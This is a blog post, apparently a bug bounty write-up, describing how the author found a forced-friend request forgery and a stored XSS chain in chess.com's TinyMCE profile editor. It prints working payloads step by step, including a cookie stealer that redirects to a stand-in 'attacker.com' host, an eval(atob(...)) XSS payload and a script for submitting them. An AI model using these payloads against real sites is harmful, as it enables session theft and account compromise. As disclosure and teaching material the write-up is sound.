---
title: 'how i won $1000 by hacking chess.com'
description: 'my 1st bug bounty !!'
date: 2026-12-29
tags: ['security', 'web', 'xss']
image: './cover.jpg'
pinned: false
draft: false
---

the title isnt clickbait, this was my first bug bounty ever :3

## the opening

earlier this year i noticed something funny about chess.com's invite flow. after someone signs up through a friend's link, the browser fires off a get request to `chess.com/registration-invite?hash=XXX`. the request happens _after_ the account is made, which means anyone who loads that url gets forced into friending whoever sent the invite. basically the old myspace worm again.

![the friend feature after signing up](./friend-feature.png)

the myspace one was samy kamkar's thing back around 2005. he put code in his profile that friended anyone who visited, then copied itself into their profile too. i clicked an invite link, spun up a new account, and opened devtools to watch what happened. right after registration, there it was: a get request to `https://chess.com/registration-invite?hash=XXX`.

![the registration-invite request in the network tab](./invite-request.png)

so if i could get a victim to make that request, i'd get a free friend. while poking around my settings i found the other piece: tinymce, a rich text editor with an image upload button.

![the tinymce editor on chess.com](./tinymce-editor.png)

stick an external image url in there and chess.com re-uploads it to its own content server, then swaps the `src` to point at the hosted copy.

![the image url getting rewritten to chess.com's content host](./reupload.png)

so external images get re-uploaded. but what if the url's host just happens to contain `chess.com`? would the check skip it and leave the original url alone? if it did, i could point it at that `registration-invite` endpoint.

![the crafted image url with chess.com in it](./osrf-payload.png)

**bingo.** it worked. i switched to my alt, visited my main profile, then checked the alt's friend list. my main account was sitting right there.

![my main account in my alt account's friend list](./forced-friend.png)

during triage the devs tried to block it. when i went to reproduce it for them, i got an error instead.

![the error message when reproducing the exploit](./blocked-error.png)

no problem. i registered a subdomain with `chess.com` in its name, redirected it to `/registration-invite`, and the block was bypassed.

![the subdomain redirect bypass](./subdomain-bypass.png)

here's what my profile looked like with the payload. one image was enough to fire the request.

![the profile page with the crafted image](./osrf-profile.png)

after reporting that, i got way more curious about tinymce itself. what else could it do? could i get xss? how solid was the sanitization? that's where it got fun.

## the middle game

typing in the editor was useless because everything got treated as plain text. so i opened burp suite, intercepted the request that saves the profile, and shoved raw html straight into the `about` field.

chess.com did strip non-whitelisted tags and attributes, so i needed to know what survived. digging through the tinymce config in `tinymce-lazy-client.js`, the `background-image` style attribute was on the allow list for `img` tags. long shot: did the image re-upload code also run over urls inside style attributes? tried it:

```markup
<p><img src="https://www.pngmart.com/files/22/Penguin-PNG-Photos.png" style="display: block; margin: 0 auto; background-image: url(https://test.com/);"> <p>
```

i genuinely couldn't believe it. the url inside `background-image` got rewritten, and somewhere in the rewrite a `"` got prepended to the new link. that closed the `style` attribute early and dumped the rest of the url into new, unfiltered attributes.

![the background-image url breaking out of the style attribute](./attribute-breakout.png)

ok so arbitrary attributes were on the table. now i needed something that would run js on image load. the rewriter seemed to split the url on `/`, turning each segment into another attribute. so i tried sticking `onload` in the url:

```markup
url('https://test.com/onload')
```

![testing an onload segment in the url](./onload-test.png)

to see how the pieces got joined, i fuzzed symbols one by one and watched the output change. a `?` ended up changing how the following attribute data was parsed, with the annoying caveat that i couldn't use `?` anywhere else in the payload. with that, i could make a real `onload` attribute:

```markup
<p><img src="https://www.pngmart.com/files/22/Penguin-PNG-Photos.png" style="display: block; margin: 0 auto; background-image: url(https://images.chesscomfiles.com/?/onload=alert);"> <p>
```

![the onload attribute being generated](./onload-alert.png)

next problem: the trailing `&quot;&quot;` caused a js syntax error every time, so nothing would run. i commented it out with `//` and tried `alert(1)`:

```markup
<p><img src="https://www.pngmart.com/files/22/Penguin-PNG-Photos.png" style="display: block; margin: 0 auto; background-image: url('https://images.chesscomfiles.com/?/onload=alert(1);//');"> <p>
```

![brackets getting filtered out](./brackets-filtered.png)

brackets were filtered. no function calls with arguments then. and honestly almost every useful symbol was gone too: quotes, commas, `^`, `&`, square brackets, `$`, `%`, the whole set. so how do you do anything useful with just an equals sign? start dumb: can i set a variable at all?

```markup
<p><img src="https://www.pngmart.com/files/22/Penguin-PNG-Photos.png" style="display: block; margin: 0 auto; background-image: url(https://images.chesscomfiles.com/?/onload='x=2;//');" class="imageUploaderImg" alt="" /></p>
```

nope. the quote got encoded to `%27` and broke the js.

![the encoded quote causing a syntax error](./quote-error.png)

then it clicked. `%27` can also be read as the end of a modulus operation. if i put an expression before it, the browser would evaluate the modulus, then keep going into the assignment after the encoded quote:

```markup
<p><img src="https://www.pngmart.com/files/22/Penguin-PNG-Photos.png" style="display: block; margin: 0 auto; background-image: url(https://images.chesscomfiles.com/?/onload=4';x=2;//');" class="imageUploaderImg" alt="" /></p>
```

**result!** assignment worked.

![the assignment payload executing](./assignment-result.png)

cool, so i could touch built-in values like `document.cookie`, except i had no way to write a string because quotes and backticks were filtered. lots of googling later i found a stackoverflow answer about regex literals: give it a pattern and read `.source`, and you get a plain string.

![the regex source trick on stackoverflow](./regex-source.png)

so i could overwrite the `PHPSESSID` cookie:

```markup
<p><img src="https://www.pngmart.com/files/22/Penguin-PNG-Photos.png" style="display: block; margin: 0 auto; background-image: url(https://images.chesscomfiles.com/?/onload=4';document.cookie=/PHPSESSID=invalid /.source;//');" class="imageUploaderImg" alt="" /></p>
```

![overwriting the PHPSESSID cookie](./overwrite-cookie.png)

overwriting a cookie is cute, but actually stealing the real ones is way better. setting `document.location` to my own server with the cookies in the url would do it. except i couldn't use `?` for query strings, and `/` was already busy being the regex delimiter.

fine, data doesn't have to go in a query string. it can go in the path, like `http:attacker.com/sensitivedata`. that still needs a `/`, but why type one when js already has strings containing a slash? `location.pathname` starts with one.

![location.pathname contains a slash](./location-pathname.png)

final cookie-stealer:

```markup
<p><img src="https://www.pngmart.com/files/22/Penguin-PNG-Photos.png" style="display: block; margin: 0 auto; background-image: url(https://images.chesscomfiles.com/?/onload=4';document.location=/http:attacker.com/.source+location.pathname+document.cookie;//');" class="imageUploaderImg" alt="" /></p>
```

![the browser redirecting to my domain with cookies in the path](./cookie-theft.png)

that got me cookies without `HttpOnly` and anything else js could reach. i pulled some sensitive account data and sent it all in the report.

## the endgame

cookie theft is nice but i still wanted full xss. the original breakout came from putting `url()` inside a `style` attribute. what if i moved that `url()` into a more direct attribute like `srcset`? probably a long shot, but attribute parsing can be weird, and maybe it would let more symbols through.

```markup
<p><img src="a.png" style="display: block; margin: 0 auto;" srcset=url(https://images.chesscomfiles.com/onerror=eval(atob("YWxlcnQoMSk=)));2+4//></p>
```

it worked. no `?` needed this time, and `(` and `"` weren't encoded, so i could base64 any js payload and run it with `eval(atob(...))`.

![full xss executing on the page](./full-xss.png)

and tinymce wasn't just on the `about me` section. the same editor was used in forum comments and blogs, so a stored payload could hit thousands of people.

xss on chess.com was already known to their team, which is pretty normal for bug bounties. the new part was the `background-image` vector. they liked the report and threw in a bonus reward.

### aside: accidental blind xss

while talking to triage about the osrf bug, they asked how i got xss to pop an alert while viewing my profile. i was confused because i hadn't got any injection working yet.

turns out staff could view old revisions of a profile, and those old revisions didn't filter out the malicious html that had been saved. my failed xss attempts were still sitting in earlier versions, and one of them fired as soon as a staff member loaded it.

## the analysis

there were two bugs stacked on top of each other.

first, the image re-upload check only looked for `chess.com` somewhere in the url. any domain containing that string, like an attacker-controlled `evil-chess.com`, skipped the re-upload. it should have compared the **root** domain to `chess.com`, or just re-uploaded every image to the cdn regardless of source.

second, sanitization ran before the html was finished. tinymce itself was up to date and blocked scripting tags and attributes. but chess.com sanitized the input, then ran more transformations over it, including the image url rewriter. that rewrote the html into something totally different after sanitization was done.

fixing the url rewriter alone isn't enough. sanitize the final html that actually gets shown, or any other post-processing step can reopen the same hole. defense in depth and all that.

## extra notes

- `friend.chess.com` didn't work for the osrf exploit. chess.com changed something about it mid-testing, so only `chess.com/registration-invite` did the job.
- the `chess.com` subdomain got my whole domain flagged as phishing by google a couple weeks later. had to contact them, explain, and get it removed manually.
- for exfiltration i could have used a subdomain like `http:sensitivedata.attacker.com` with wildcard dns and a cloudflare worker logging requests, instead of the path trick. more setup, so i didn't bother.
- burp wasn't strictly required either. a python script does the same thing:

```python
import requests
import urllib3

cookies = {
    # ...
}

headers = {
    # ...
}

data = {
    'profile[firstName]': 'Abhinav',
    'profile[lastName]': '',
    'profile[location]': '',
    'profile[country]': '164',
    'profile[language]': '10',
    'profile[contentLanguage][contentLanguage]': 'default_and_user',
    'profile[timezone]': 'Asia/Kolkata',
    'profile[ratingType]': '',
    'profile[fideRating]': '',
    'profile[about]': '<p>payload here</p>',
    'profile[save]': '',
    'profile[_token]': 'xxxx',
}

while True:
    data['profile[about]'] = input()
    response = requests.post(
        'https://www.chess.com/settings',
        cookies=cookies,
        headers=headers,
        data=data,
    )
    print(response)
```

**disclaimer:** this was under chess.com's bug bounty program and stayed strictly in scope. only test sites you have permission to test.
